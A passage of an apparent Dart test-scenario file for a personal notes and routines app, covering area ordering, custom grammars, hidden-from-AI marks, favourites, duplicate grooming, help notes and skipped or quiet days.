      final wave = places.addArea('～').id;
      final smile = places.addArea('😀').id;
      read();
      store.moveArea(car, 99);
      read();
      store.setAreaOrder([smile, 'area:gone', home]);
      read();
      final topic = places.addTopic(home, 'Kitchen').id;
      order(jsonEncode([wave, 'area:gone', topic, 7, null, wave, car]));
      read();
      for (final value in ['not json', '{"a":1}', '"$work"', '']) {
        order(value);
        read();
      }
      order(jsonEncode([car, work]), date: DateTime.utc(2025, 1, 1));
      read();
      store.moveArea(home, 1);
      read();
      places.deleteArea(work, NotesGo.unsorted);
      read();
      places.plantStarterSet({'household'});
      final household = Places.starterId(PlaceKeys.typeArea, 'household');
      store.moveArea(household, 0);
      read();
      store.share(household);
      read();
    },
  ),
  (
    name: 'area-order-shown',
    about:
        'The person\'s own order of the Areas by the name the app shows '
        '(#280), German names for the starter Areas here: the whole Starter '
        'Set and "bike", "Bike", "İnbox", "Zoo", "ΣΑΣ", "σας", "～" and "😀" '
        'with no order, by the name shown in lower case, "Bike" after '
        '"bike" by id; the first Area shown moved to the front and an order '
        'naming it, which write nothing; a starter Area moved to the second '
        'place as shown; "Banana" and "apple" missing from the order by '
        'name in lower case; a starter Area shared under a new id, keeping '
        'its place, and "avocado" after it still among those missing by '
        'name. `area_order.json` holds the Areas in order after each length '
        'of the log, by stored name and by the name shown.',
    build: (store) {
      const german = {
        'household': 'Haushalt',
        'work': 'Arbeit',
        'car': 'Auto',
        'health': 'Gesundheit',
      };
      String de(Area area) => german[area.starter] ?? area.name;
      final places = Places(store);
      void read() => _areaOrderShownReads.add({
        'entries': store.allEntries().length,
        'stored': [for (final area in store.areasInOrder()) area.id],
        'shown': [for (final area in store.areasInOrder(shown: de)) area.id],
      });
      String starter(String slug) => Places.starterId(PlaceKeys.typeArea, slug);
      places.plantStarterSet(german.keys.toSet());
      // "Bike" beside "bike", as it may arrive from elsewhere (obf-1220).
      for (final name in ['bike', 'Bike', 'İnbox', 'Zoo', 'ΣΑΣ', 'σας']) {
        _arrivedArea(store, name);
      }
      places.addArea('～');
      places.addArea('😀');
      Notes(store).capture('Oil change', place: starter('car'));
      read();
      store.moveArea(starter('work'), 0, shown: de);
      store.setAreaOrder([starter('work')], shown: de);
      read();
      store.moveArea(starter('household'), 1, shown: de);
      read();
      places.addArea('Banana');
      places.addArea('apple');
      read();
      store.share(starter('car'));
      read();
      places.addArea('avocado');
      read();
    },
  ),
  (
    name: 'added-grammars',
    about:
        'The person\'s own grammars (obf-1037): one added, and again, which '
        'writes nothing; a file refused, which writes nothing; one of the '
        'scope of a built-in one, replacing it in its place; a newer file '
        'of a scope added before; two more whose scopes sort by UTF-16 code '
        'units; texts no app writes, one that does not read and one kept '
        'under another scope; one removed, and again, which writes nothing; '
        'the built-in one back by Remove. `added_grammars.json` holds what '
        'each length of the log reads as.',
    build: (store) {
      void read() {
        final grammars = store.grammars;
        _addedGrammarReads.add({
          'entries': store.allEntries().length,
          'all': [for (final g in grammars.all) g.scope],
          'added': [for (final g in grammars.added) g.name],
          'fences': [
            for (final name in ['cbl', 'rs', 'rust', 'zz'])
              grammars.forFence(name)?.scope,
          ],
        });
      }

      String grammar(String name, String scope) =>
          'name: $name\nscope: $scope\nfile_extensions: [cbl, rs]\n'
          'contexts:\n  main:\n    - match: \'\\bMOVE\\b\'\n'
          '      scope: keyword\n';
      void add(String source) => store.addGrammar(utf8.encode(source));
      read();
      add(grammar('COBOL', 'source.cobol'));
      read();
      add(grammar('COBOL', 'source.cobol'));
      read();
      try {
        add('name: X\nscope: source.x\ncontexts:\n  main:\n    - match: a++\n');
      } on GrammarRefused {
        // Nothing written.
      }
      read();
      add(grammar('My Rust', 'source.rust'));
      read();
      add(grammar('COBOL 85', 'source.cobol'));
      read();
      add(grammar('Ä', 'source.ä'));
      add(grammar('ZZ', 'source.😀'));
      read();
      store.append(
        PersonSettingKeys.entity,
        PersonSettingKeys.grammar('source.broken'),
        'name: [x\n',
      );
      store.append(
        PersonSettingKeys.entity,
        PersonSettingKeys.grammar('source.go'),
        grammar('Not Go', 'source.notgo'),
      );
      read();
      store.removeGrammar('source.cobol');
      read();
      store.removeGrammar('source.cobol');
      read();
      store.removeGrammar('source.rust');
      read();
    },
  ),
  (
    name: 'hidden-from-ai',
    about:
        'Hidden from AI (#267): a Note in a Topic of an Area and its Amend, '
        'a Note of the Area itself, a Note filed nowhere with another '
        'merged into it, and a Note of a second Area; the first Area '
        'marked, then the Note filed nowhere, the same again, which writes '
        'nothing; a value no app writes on the Note of the second Area; '
        'the mark taken off the Note filed nowhere and set again; an Area '
        'shared; refused: the first Area shared, the second shared once its '
        'Note is marked, the marked Note and the Note of the first Area filed '
        'into the Shared Area, the Note of the first Area sent, Packs of the '
        'second Area and of the marked Note; the Note of the first Area filed out of it, and the '
        'mark taken off the first Area. `hidden_from_ai.json` holds after '
        'each length of the log the marks, the marks hiding each entity and '
        'where the mark may be set, and each refusal with the marks named.',
    build: (store) {
      final places = Places(store);
      final notes = Notes(store);
      final health = places.addArea('Health').id;
      final back = places.addTopic(health, 'Back').id;
      final home = places.addArea('Home').id;
      final physio = notes.capture('Physio #health/back', place: back).id;
      final exercises = notes.amend(physio, 'Exercises').id;
      final doctor = notes.capture('Doctor', place: health).id;
      final diary = notes.capture('Diary').id;
      final later = notes.capture('Diary, later').id;
      notes.merge(later, diary);
      final recipe = notes.capture('Recipe', place: home).id;
      final watched = [
        health,
        back,
        home,
        physio,
        exercises,
        doctor,
        diary,
        later,
        recipe,
      ];
      final offered = [health, back, home, physio, diary, 'note:gone'];
      void read() => _hiddenFromAiReads.add({
        'entries': store.allEntries().length,
        'marks': store.hiddenFromAiMarks().toList()..sort(),
        'hidden': {for (final id in watched) id: store.hiddenFromAiBy(id)},
        'mayHide': {for (final id in offered) id: store.mayHideFromAi(id)},
      });
      void refused(String action, List<String> ids, void Function() act) {
        try {
          act();
        } on HiddenFromAiRefused catch (e) {
          _hiddenFromAiRefusals.add({
            'entries': store.allEntries().length,
            'action': action,
            'ids': ids,
            'marks': e.marks,
          });
          return;
        }
        throw StateError('$action was not refused');
      }

      read();
      store.setHiddenFromAi(health, true);
      read();
      store.setHiddenFromAi(diary, true);
      read();
      store.setHiddenFromAi(diary, true);
      read();
      store.append(HiddenFromAiKeys.of(recipe), HiddenFromAiKeys.hidden, 'yes');
      read();
      store.setHiddenFromAi(diary, false);
      read();
      store.setHiddenFromAi(diary, true);
      read();
      final family = store.share(places.addArea('Family').id);
      read();
      refused('share', [health], () => store.share(health));
      store.setHiddenFromAi(recipe, true);
      read();
      refused('share', [home], () => store.share(home));
      refused('file', [diary, family], () => notes.file(diary, family));
      refused('file', [doctor, family], () => notes.file(doctor, family));
      refused('send', [doctor], () => sentItemOf(store, doctor));
      refused('pack', [home], () => store.packOf(home));
      refused('pack', [diary], () => store.packOf(diary));
      notes.file(doctor, home);
      read();
      store.setHiddenFromAi(health, false);
      read();
    },
  ),
  (
    name: 'favourites',
    about:
        'Favourites (obf-1208): Areas Health with a Topic Back and Home with '
        'a Topic Kitchen, an Area Family shared, Ben\'s Device given a role '
        'there as a Member, and Notes in Back, Health, Kitchen and Family and '
        'four filed nowhere: "Passport number", one to go into the trash and '
        'two to be merged; Home, Health, Back and six Notes starred, Home '
        'again, which writes nothing; a value no app writes on the Note '
        'merged into; the star taken off Home; Home moved to the front and '
        'starred again; a starred Note in the trash and another merged; the '
        'Topic Back deleted, its Note into Health. `favourites.json` holds '
        'after each length of the log what is starred, the place Favourites '
        'and the same with Health closed, and where a star may be set; then, '
        'read with the second Device of the writer paired as its own, its '
        'stars (`desk.jsonl`: Kitchen starred, the star taken off "Passport '
        'number") and Ben\'s, later and counting for nothing (`ben.jsonl`: '
        'the Note of Family and Family starred, the star taken off the Note '
        'of Kitchen), the same once more (`foreign`).',
    build: (store) {
      final places = Places(store);
      final notes = Notes(store);
      final health = places.addArea('Health').id;
      final back = places.addTopic(health, 'Back').id;
      final home = places.addArea('Home').id;
      final kitchen = places.addTopic(home, 'Kitchen').id;
      final family = store.share(places.addArea('Family').id);
      final ben = deviceIdFromKey(SigningKey.fromSeed(_restoredSeed).publicKey);
      store.invite(family, ben, role: AreaRole.member, profile: ben);
      final physio = notes.capture('Physio', place: back).id;
      final doctor = notes.capture('Doctor', place: health).id;
      final recipe = notes.capture('Recipe', place: kitchen).id;
      final milk = notes.capture('Milk', place: family).id;
      final passport = notes.capture('Passport number').id;
      final old = notes.capture('Old list').id;
      final diary = notes.capture('Diary').id;
      final later = notes.capture('Diary, later').id;
      _favouriteIds
        ..clear()
        ..addAll({
          'health': health,
          'home': home,
          'kitchen': kitchen,
          'family': family,
          'recipe': recipe,
          'milk': milk,
          'passport': passport,
        });
      _favouriteWatched
        ..clear()
        ..addAll([
          health,
          back,
          home,
          kitchen,
          family,
          physio,
          doctor,
          recipe,
          milk,
          passport,
          old,
          diary,
          later,
          'note:gone',
        ]);
      void read() => _favouriteReads.add({
        'entries': store.allEntries().length,
        ..._favouritesOf(store),
      });
      read();
      for (final id in [
        home,
        health,
        back,
        physio,
        doctor,
        recipe,
        passport,
        old,
        later,
      ]) {
        store.setStarred(id, true);
      }
      read();
      store.setStarred(home, true);
      read();
      store.append(StarKeys.of(diary), StarKeys.starred, 'yes');
      read();
      store.setStarred(home, false);
      read();
      store.moveArea(home, 0);
      store.setStarred(home, true);
      read();
      notes.trash(old);
      notes.merge(later, diary);
      read();
      places.deleteTopic(back, NotesGo.area);
      read();
    },
  ),
  (
    name: 'relations',
    about:
        'Relations between Notes (obf-1237): an Area Health with a Topic '
        'Back, an Area Family shared, Ben\'s Device given a role there as a '
        'Member; "Trip to Rome" with two days part of it, the second '
        'following the first, "Anna" met there with a note, "Physio '
        'exercises" in Back about Anna and the trip related to "Milk" in '
        'Family; refused: the same Relation again, one to itself, to a Note '
        'that is not there, kinds that are no names and a note too long; '
        'written as no app writes them: a kind no app here knows with a key '
        'more, a value that is no JSON, one pointing at an Area, one at '
        'its own Note and one whose note is a number; the Relation to Milk '
        'removed; a day moved to the trash and back; a Note related to Anna '
        'merged into the trip and the Merge undone; Anna holding the trip '
        '(obf-1363). `relations.json` holds the kinds the app makes and '
        'after each length of the log what each Note shows, the same with '
        'Health closed, what each holds, where a Relation may be made and '
        'removed; then, read with Ben\'s Relation on Milk, which counts for '
        'nothing (`ben.jsonl`), the same once more (`foreign`).',
    build: _relationsScenario,
  ),
  (
    name: 'parts',
    about:
        'A Note shown with its parts as one document (obf-1238): an Area '
        'Health; "Trip to Rome" with three days part of it, the third in '
        'Health, the first also part of "Italy", the trip related to '
        '"Anna"; a second Relation of the second day to the trip, as two '
        'Devices make one at once; the parts ordered third, first, second, '
        'then only the first two given, the third keeping its place, then '
        'the same order once more, which writes nothing; refused: a part '
        'twice, a Note that is no part and the trip itself; written as no '
        'app writes it: an order naming a Note not there, an empty name '
        'and no Note; the first day moved to the trash and back; the order '
        'removed; "Italy" moved to the trash. `parts.json` holds after each '
        'length of the log each Note\'s parts in order, the same with '
        'Health closed, its other Relations, the order it holds and '
        'whether its parts may be ordered.',
    build: _partsScenario,
  ),
  (
    name: 'grooming',
    about:
        'Grooming (obf-1209): Areas From Keep, Secrets (locked), Diary and '
        'Family (shared); in From Keep two Notes marked as made by its '
        'Import, one "License ABC-123" with a Reminder, the same text in '
        'Secrets and filed nowhere; a Note linking to that License in its '
        'text and in an Amend; three Checklists "Packing", two with the same '
        'Lines; four Logins "Mail", two with every field the same, one with '
        'another password, one with another address; "Milk" twice in '
        'Family; "Headache" twice in Diary a day apart; an empty Note, an '
        'empty Checklist, a Checklist with its Line checked and a Shopping '
        'List with its Line struck; then (obf-1210) "Garden plan" in four '
        'lines with a Reminder, the same with a fifth line and a Note linking '
        'to the first; "Recipes" in Secrets and its "(conflicted copy '
        '2026-08-18)"; "Packing list" and its "18-08-2026 (conflict 2)"; two '
        'Notes about a lighthouse with many rare words in common; two Logins '
        'of "ada" for bank.example; a Checklist and a Plain Note "Holiday"; '
        'then (obf-1250) an Area Hobbies with an empty Topic Knitting, an '
        'empty Topic Dreams in Diary and Codes in Secrets, an Area Old '
        'receipts holding only a Note in the trash, an Area Bikes holding '
        'only a Note merged into one filed nowhere, an empty help Area and '
        'an empty Area for people; then (obf-1274) two Persons "Anna Schmidt" '
        'with every field the same and one with another phone number; then '
        '(obf-1282) Persons "Ben Weber" with +49 171 5550199, "ben  weber" '
        'with 0171 5550199 and ben@example.org, "Ben Weber" with '
        'BEN@example.org only and "Ben Weber" with another phone number, '
        'and two "Carla" with neither phone nor email, one working at Acme. '
        '`grooming.json` holds the Area taken as '
        'locked, the groups Grooming finds before and after Do it on each '
        'group of duplicates, junk, older versions, one subject and empty '
        'places, with the length of the log each read was made at, and the '
        'Notes each Do it moved to the Trash or merged and the places it '
        'deleted; each read also holds the groups of each section on its own, '
        'and `setting` the ticked sections Junk and Versions as this Device '
        'keeps them (obf-1271).',
    build: (store) {
      final places = Places(store);
      final notes = Notes(store);
      final checklists = Checklists(store);
      final shopping = ShoppingLists(store);
      final logins = Logins(store);
      final grooming = Grooming(store);
      final keep = places.addArea('From Keep').id;
      final secrets = places.addArea('Secrets').id;
      final diary = places.addArea('Diary').id;
      final family = store.share(places.addArea('Family').id);
      _groomingLocked = secrets;
      final card = notes.capture('Library card 0815', place: keep).id;
      final license = notes.capture('License ABC-123', place: keep).id;
      for (final id in [card, license]) {
        store.append(id, ImportKeys.importArea, keep);
      }
      notes.capture('License ABC-123', place: secrets);
      notes.capture('License ABC-123\r\n');
      Routines(store)
          .spawn(license, Schedule(start: Day(2026, 2, 1), times: [_at(9)]));
      final link = AppLink(AppLinkKind.note, license).url;
      final pointing = notes
          .capture('See [the license]($link)', format: TextFormats.markdown)
          .id;
      notes.amend(pointing, '[Again]($link)', format: TextFormats.markdown);
      for (final lines in [
        ['Socks', 'Shirt'],
        ['Socks', 'Shirt'],
        ['Socks', 'Towel'],
      ]) {
        final id = notes.capture('Packing').id;
        checklists.make(id);
        for (final line in lines) {
          checklists.add(id, line);
        }
      }
      for (final (password, address) in [
        ('secret', 'mail.example'),
        ('secret', 'mail.example'),
        ('other', 'mail.example'),
        ('secret', 'shop.example'),
      ]) {
        final id = notes.capture('Mail').id;
        logins.make(id);
        logins.setUsername(id, 'ada');
        logins.setPassword(id, password);
        logins.setAddresses(id, [address]);
      }
      notes.capture('Milk', place: family);
      notes.capture('Milk', place: family);
      notes.capture('Headache', place: diary);
      _tick = _tick.add(const Duration(days: 1));
      notes.capture('Headache', place: diary);
      notes.capture('');
      final emptyList = notes.capture('').id;
      checklists.make(emptyList);
      final trip = notes.capture('Trip').id;
      checklists.make(trip);
      checklists.check(checklists.add(trip, 'Socks'));
      final groceries = notes.capture('Groceries').id;
      shopping.make(groceries);
      final milk = shopping.add(groceries, 'Milk', _europe);
      // A time set, as a new Line is Once (obf-1356): Milk stays struck.
      shopping.setReappear(milk, Reappear.after(1, ReappearUnit.week));
      shopping.check(milk, _europe);
      final shorter = notes
          .capture(
            'Garden plan\nTomatoes by the wall\nBeans along the fence\nHerbs',
          )
          .id;
      notes.capture(
        'Garden plan\nTomatoes by the wall\nBeans along the fence\nHerbs\n'
        'Water at seven',
      );
      Routines(store)
          .spawn(shorter, Schedule(start: Day(2026, 2, 2), times: [_at(8)]));
      notes.capture(
        'See [the plan](${AppLink(AppLinkKind.note, shorter).url})',
        format: TextFormats.markdown,
      );
      notes.capture('Recipes\nPancakes: flour, milk, eggs', place: secrets);
      notes.capture('Recipes (conflicted copy 2026-08-18)\nPancakes: flour');
      notes.capture('Packing list\nSocks\nShirt');
      notes.capture('Packing list 18-08-2026 (conflict 2)\nSocks');
      notes.capture(
        'Lighthouse budget\nBrandt carpentry quote, scaffolding rental, '
        'Kessler permit, Juniper lane',
      );
      notes.capture(
        'Call Brandt about the scaffolding\nKessler permit due, Juniper lane '
        'access, lighthouse paint',
      );
      for (final (password, address) in [
        ('old', 'https://www.bank.example/login'),
        ('new', 'bank.example'),
      ]) {
        final id = notes.capture('Bank').id;
        logins.make(id);
        logins.setUsername(id, 'ada');
        logins.setPassword(id, password);
        logins.setAddresses(id, [address]);
      }
      checklists.make(notes.capture('Holiday\nPack').id);
      notes.capture('Holiday\nFlights booked');
      places.addTopic(places.addArea('Hobbies').id, 'Knitting');
      places.addTopic(diary, 'Dreams');
      places.addTopic(secrets, 'Codes');
      final receipts = places.addArea('Old receipts').id;
      notes.trash(notes.capture('Receipt 2019', place: receipts).id);
      final bikes = places.addArea('Bikes').id;
      notes.merge(
        notes.capture('Tyre pressure', place: bikes).id,
        notes.capture('Bicycle repair').id,
      );
      final help = HelpNotes.areaId('ada');
      store.append(help, PlaceKeys.type, PlaceKeys.typeArea);
      store.append(help, PlaceKeys.name, 'Old Brain Fix');
      PersonNotes(store).makePeopleArea('People');
      // Persons (obf-1274): two with every field the same, one with
      // another phone number.
      final persons = PersonNotes(store);
      for (final phone in ['0171 5550123', '0171 5550123', '030 1234567']) {
        final id = notes.capture('Anna Schmidt').id;
        persons
          ..make(id)
          ..setPhones(id, [PersonPhone(number: phone)]);
      }
      // Persons that are one (obf-1282): by a phone number, then an email
      // address, one Ben of another number, and two without either.
      for (final (i, (name, phone, email)) in [
        ('Ben Weber', '+49 171 5550199', null),
        ('ben  weber', '0171 5550199', 'ben@example.org'),
        ('Ben Weber', null, 'BEN@example.org'),
        ('Ben Weber', '0172 5550111', null),
        ('Carla', null, null),
        ('Carla', null, null),
      ].indexed) {
        final id = notes.capture(name).id;
        persons
          ..make(id)
          ..setPhones(id, [if (phone != null) PersonPhone(number: phone)])
          ..setEmails(id, [if (email != null) PersonEmail(address: email)])
          // The last Carla works somewhere, so the two are no copies.
          ..setText(id, PersonKeys.company, i == 5 ? 'Acme' : null);
      }
      void read() => _groomingReads.add({
        'entries': store.allEntries().length,
        'groups': _groomingOf(store),
        // Each section on its own (obf-1271).
        'sections': {
          for (final section in GroomingSection.values)
            section.name: _groomingOf(store, shown: {section}),
        },
      });
      read();
      store.groomingSections = {GroomingSection.junk, GroomingSection.versions};
      _groomingSetting = store.localSetting('groomingSections');
      final groups =
          grooming.search(wallClock: _europe, locked: {secrets}) ??
          (throw StateError('stopped'));
      for (final group in groups) {
        switch (group) {
          case Duplicates():
            _groomingDone.add(
              grooming.keepDuplicate(group, wallClock: _europe),
            );
          case Junk():
            _groomingDone.add(grooming.trashJunk(group, wallClock: _europe));
          case ImportArea() || SameName() || SamePerson():
            break;
          case MergeGroup():
            _groomingDone.add(grooming.mergeGroup(group));
          case EmptyPlaces():
            _groomingDone.add(
              grooming.deleteEmpty(group, group.places, locked: {secrets}),
            );
        }
      }
      read();
    },
  ),
  (
    name: 'help',
    about:
        'The help Notes (#180, ADR 0042, ADR 0055): a fresh install makes '
        'nothing, neither Quick start nor What the icons mean nor a What\'s '
        'new, and records its version; the same start again makes nothing; '
        'an update to 0.4.1 in German makes its What\'s new only, in the '
        'Area "Old Brain Fix"; that What\'s new deleted, with no version '
        'recorded, an update makes the What\'s new of 0.4.0 in English and '
        'nothing deleted again; the Area deleted, an update to 0.5.0 makes '
        'it again with its What\'s new, formatted, its notes escaped and its '
        'links to the guide under "In the guide" (obf-1248). `help.json` '
        'holds the ids each step made.',
    build: (store) {
      store.applyProfileDefaults(name: 'Ada');
      final help = HelpNotes(store);
      void make(String version, {required bool fresh, String lang = 'en'}) =>
          _helpMade.add(
            help.makeDue(
              version: version,
              fresh: fresh,
              language: lang,
              texts: lang == 'de' ? _helpGerman : _helpEnglish,
              whatsNew: _helpBundle,
            ),
          );
      make('0.4.0', fresh: true);
      make('0.4.0', fresh: true);
      final person = store.ownProfile!.id;
      make('0.4.1', fresh: false, lang: 'de');
      Notes(store).trash(HelpNotes.whatsNewId(person, '0.4.1'));
      store.removeLocalSetting(HelpNotes.versionSetting);
      make('0.4.1', fresh: false);
      Places(store).deleteArea(HelpNotes.areaId(person), NotesGo.trash);
      make('0.5.0', fresh: false);
    },
  ),
  (
    name: 'help-aliases',
    about:
        'One help Area after two Profiles met (obf-1222, ADR 0042): Ada\'s '
        'computer makes the What\'s new of 0.4.0 and 0.4.1 in its help Area, '
        'with a Topic "Tips" and a Note in it; the help Area and the What\'s '
        'new of 0.4.0 and 0.5.0 her phone made under its own Profile id '
        'arrive; the computer takes the phone\'s Profile over '
        '(`help-aliases/profile.json`, signed by the joiner\'s key), its own '
        'id becoming the alias. Joining the aliases files the alias\'s help '
        'Area into the kept one with its Topic and deletes it, and sends the '
        'alias\'s copy of the What\'s new of 0.4.0 to the trash; a second '
        'join writes nothing. The kept Area deleted with its Notes sent back '
        'to Unsorted, a Note arrives still filed in the alias\'s Area that '
        'is gone: joining makes the kept Area again and files the Note into '
        'it; one more join writes nothing.',
    build: (store) {
      final joiner = SigningKey.fromSeed(_joinerSeed);
      store
        ..applyProfileDefaults(name: 'Ada')
        ..takeOwnProfile(null, from: joiner.publicKey);
      final help = HelpNotes(store);
      help.makeDue(
        version: '0.4.1',
        fresh: false,
        language: 'en',
        texts: _helpEnglish,
        whatsNew: _helpBundle,
      );
      final mine = HelpNotes.areaId(store.ownProfile!.id);
      final tips = Places(store).addTopic(mine, 'Tips');
      Notes(store).capture('Ask about backups', place: tips.id);
      // What the phone wrote under its Profile id, as it arrives.
      const phone = _helpAliasKept;
      final area = HelpNotes.areaId(phone);
      store.append(area, PlaceKeys.type, PlaceKeys.typeArea);
      store.append(area, PlaceKeys.name, 'Old Brain Fix');
      store.append(area, PlaceKeys.colour, HelpNotes.areaColour);
      store.append(area, PlaceKeys.icon, HelpNotes.areaIcon);
      for (final v in ['0.4.0', '0.5.0']) {
        final id = HelpNotes.whatsNewId(phone, v);
        final text = "What's new in $v\n\n${_helpBundle[v]?['en']}";
        store.append(id, NoteKeys.type, NoteKeys.typeNote);
        store.append(id, NoteKeys.captured, '2026-01-01T09:00:00.000Z');
        store.append(
          id,
          NoteKeys.text,
          StoredText.of(TextFormats.plain, text).encode(),
        );
        store.append(id, NoteKeys.place, area);
      }
      store.takeOwnProfile(_helpAliasProfile(), from: joiner.publicKey);
      help.joinAliases();
      help.joinAliases();
      Places(store).deleteArea(area, NotesGo.unsorted);
      const late = 'note:late';
      store.append(late, NoteKeys.type, NoteKeys.typeNote);
      store.append(late, NoteKeys.captured, '2026-01-01T09:30:00.000Z');
      store.append(
        late,
        NoteKeys.text,
        StoredText.of(TextFormats.plain, 'Read the guide').encode(),
      );
      store.append(late, NoteKeys.place, mine);
      help.joinAliases();
      help.joinAliases();
    },
  ),
  (
    name: 'edits',
    about:
        'What the desktop writes beyond the other scenarios: Areas and '
        'Topics made and renamed, an Area coloured and given an icon, '
        'another one with both cleared again; Notes captured with each '
        'Nudge time, some into a place; Notes filed and filed again; Topics '
        'deleted with their Notes sent back to Unsorted (one that spawned a '
        'Routine included), into the Area and into the trash, and an empty '
        'one; Areas deleted with their Topics, their Notes sent into the '
        'trash and back to Unsorted; a Note with an Amend merged into '
        'another and its Merge undone; a Note filed from Unsorted and sent '
        'back to Unsorted (#268).',
    build: (store) {
      final notes = Notes(store);
      final places = Places(store);
      final home = places.addArea('Hom');
      places.rename(home.id, 'Home');
      places.setColour(home.id, '00838F');
      places.setIcon(home.id, 'home');
      final post = places.addTopic(home.id, 'Post');
      final bills = places.addTopic(home.id, 'Bils');
      places.rename(bills.id, 'Bills');
      final junk = places.addTopic(home.id, 'Junk');
      final empty = places.addTopic(home.id, 'Empty');
      final errands = places.addArea('Errands');
      places.setColour(errands.id, 'C62828');
      places.setIcon(errands.id, 'shopping');
      places.setColour(errands.id, null);
      places.setIcon(errands.id, null);
      final shop = places.addTopic(errands.id, 'Shop');
      final garage = places.addArea('Garage');
      final tools = places.addTopic(garage.id, 'Tools');
      final plumber = notes.capture(
        'Call the plumber',
        nudgeIn: const Duration(minutes: 10),
      );
      final plants = notes.capture(
        'Water the plants',
        nudgeIn: const Duration(minutes: 30),
      );
      final passport = notes.capture(
        'Renew the passport',
        nudgeIn: Notes.defaultNudge,
      );
      final hour = Notes.defaultNudge;
      notes.capture('Pay the rent', place: bills.id, nudgeIn: hour);
      notes.capture('Old flyer', place: junk.id, nudgeIn: hour);
      notes.capture('Buy stamps', place: shop.id, nudgeIn: hour);
      notes.capture('Return the drill', place: errands.id, nudgeIn: hour);
      notes.capture('Oil the saw', place: tools.id, nudgeIn: hour);
      notes.capture('Sweep the floor', place: garage.id, nudgeIn: hour);
      notes.file(plumber.id, post.id);
      notes.file(plumber.id, bills.id);
      notes.file(plants.id, post.id);
      notes.file(passport.id, post.id);
      // A Routine was spawned from it on another Device.
      store.append(
        passport.id,
        NoteKeys.spawned,
        DateTime.utc(2026, 1, 1, 12).toIso8601String(),
      );
      places.deleteTopic(post.id, NotesGo.unsorted);
      places.deleteTopic(bills.id, NotesGo.area);
      places.deleteTopic(junk.id, NotesGo.trash);
      places.deleteTopic(empty.id, NotesGo.unsorted);
      places.deleteArea(errands.id, NotesGo.trash);
      places.deleteArea(garage.id, NotesGo.unsorted);
      final keys = notes.capture(
        'Spare keys at the neighbours',
        place: home.id,
      );
      notes.amend(keys.id, 'Back by Friday');
      final holiday = notes.capture('Neighbours on holiday');
      notes.merge(keys.id, holiday.id);
      notes.undoMerge(keys.id);
      final glasses = notes.capture('Reading glasses at the office');
      notes.file(glasses.id, home.id);
      notes.unfile(glasses.id);
    },
  ),
  (
    name: 'not-today',
    about:
        'Occurrences answered without being Done (#269): a daily Routine '
        'Done, skipped ahead, skipped as tapped on a notification and '
        'Missed; a weekly one moved to tomorrow and on again; a Reminder '
        'moved to tomorrow; an all-day Routine moved onto a day that has '
        'its own, and one skipped and unskipped; a Skip on one Occurrence '
        'turned into a Tomorrow; a Routine every other day skipped, moved to '
        'tomorrow and Done after all, then rescheduled to another time, '
        'which drops what Tomorrow added; and skips under keys and with '
        'values no '
        'app writes, a later word after the moment, and a Tomorrow on what '
        'is no Occurrence.',
    build: (store) {
      final routines = Routines(store);
      void jump(Duration by) => _tick = _tick.add(by);
      Occurrence on(int day, [ClockTime? time]) =>
          Occurrence(Day(2026, 1, day), time);
      Schedule daily(List<ClockTime> times, [String rule = 'FREQ=DAILY']) =>
          Schedule(
            start: Day(2026, 1, 1),
            times: times,
            rule: Recurrence.parse(rule),
          );
      final stretch = routines.create('Stretch', daily([_at(7)]));
      final bins = routines.create(
        'Take out the bins',
        Schedule(
          start: Day(2026, 1, 2),
          times: [_at(8)],
          rule: Recurrence.parse('FREQ=WEEKLY;BYDAY=FR'),
        ),
      );
      final call = routines.create(
        'Call the bank',
        Schedule(start: Day(2026, 1, 3), times: [_at(10)]),
      );
      final walk = routines.create('Walk', daily([]));
      final plants = routines.create(
        'Water the plants',
        daily([_at(18)], 'FREQ=DAILY;INTERVAL=2'),
      );
      routines.markDone(stretch.id, on(2, _at(7)));
      routines.skip(stretch.id, on(3, _at(7)));
      routines.tomorrow(walk.id, on(2));
      routines.skip(walk.id, on(5));
      routines.unskip(walk.id, on(5));
      // 09:00 on the 2nd: the bins wait a day, and then another.
      jump(const Duration(hours: 22));
      routines.tomorrow(bins.id, on(2, _at(8)));
      routines.skip(call.id, on(3, _at(10)));
      jump(const Duration(days: 1));
      routines.tomorrow(bins.id, on(3, _at(8)));
      routines.tomorrow(call.id, on(3, _at(10)));
      Alarms(store).applySkip(
        stretch.id,
        on(6, _at(7)).key,
        DateTime.utc(2026, 1, 3, 9, 30),
      );
      routines.skip(plants.id, on(1, _at(18)));
      routines.tomorrow(plants.id, on(3, _at(18)));
      routines.markDone(plants.id, on(3, _at(18)));
      routines.reschedule(plants.id, daily([_at(19)], 'FREQ=DAILY;INTERVAL=2'));
      // As no app writes them.
      store.append(
        stretch.id,
        '${RoutineKeys.skipPrefix}Rude',
        '2026-01-03T09:00:00.000Z tomorrow',
      );
      store.append(stretch.id, RoutineKeys.skip(on(7, _at(7))), 'Rude');
      store.append(
        stretch.id,
        RoutineKeys.skip(on(8, _at(7))),
        '2026-02-30T09:00:00.000Z tomorrow',
      );
      store.append(
        stretch.id,
        RoutineKeys.skip(on(9, _at(7))),
        '2026-01-03T09:00:00.000123Z later',
      );
      store.append(
        bins.id,
        '${RoutineKeys.skipPrefix}2026-01-06T03:00',
        '2026-01-03T09:00:00.000Z tomorrow',
      );
    },
  ),
  (
    name: 'quiet-day',
    about:
        'Quiet days (obf-1044): a Routine twice a day, a weekly one '
        'Re-nagging into a quiet day, an all-day one, a Reminder with '
        'Heads-ups and an Unsorted Note; one day made quiet until '
        'midnight, a later one made quiet and ended in the afternoon; and '
        'quiet days under keys and with values no app writes.',
    build: (store) {
      final routines = Routines(store);
      void jump(Duration by) => _tick = _tick.add(by);
      routines.create(
        'Take the pills',
        Schedule(
          start: Day(2026, 1, 1),
          times: [_at(8), _at(20)],
          rule: Recurrence.parse('FREQ=DAILY'),
        ),
      );
      routines.create(
        'Stretch',
        Schedule(
          start: Day(2026, 1, 5),
          times: [_at(9)],
          rule: Recurrence.parse('FREQ=WEEKLY;BYDAY=MO'),
        ),
      );
      routines.create(
        'Walk',
        Schedule(
          start: Day(2026, 1, 1),
          times: const [],
          rule: Recurrence.parse('FREQ=DAILY'),
        ),
      );
      final dentist = routines.create(
        'Dentist',
        Schedule(start: Day(2026, 1, 7), times: [_at(10)]),
      );
      routines.setHeadsUps(dentist.id, [60, 1440]);
      Notes(store).capture('Call Grandma back');
      // Tuesday the 6th, 13:00: quiet until midnight.
      jump(const Duration(days: 5, hours: 2));
      store.quietToday(_europe);
      store.quietToday(_europe);
      // Thursday the 8th, 08:00: quiet, and ended at 14:00.
      jump(const Duration(hours: 43));
      store.quietToday(_europe);
      jump(const Duration(hours: 6));
      store.endQuietDay(_europe);
      store.endQuietDay(_europe);
      // As no app writes them.
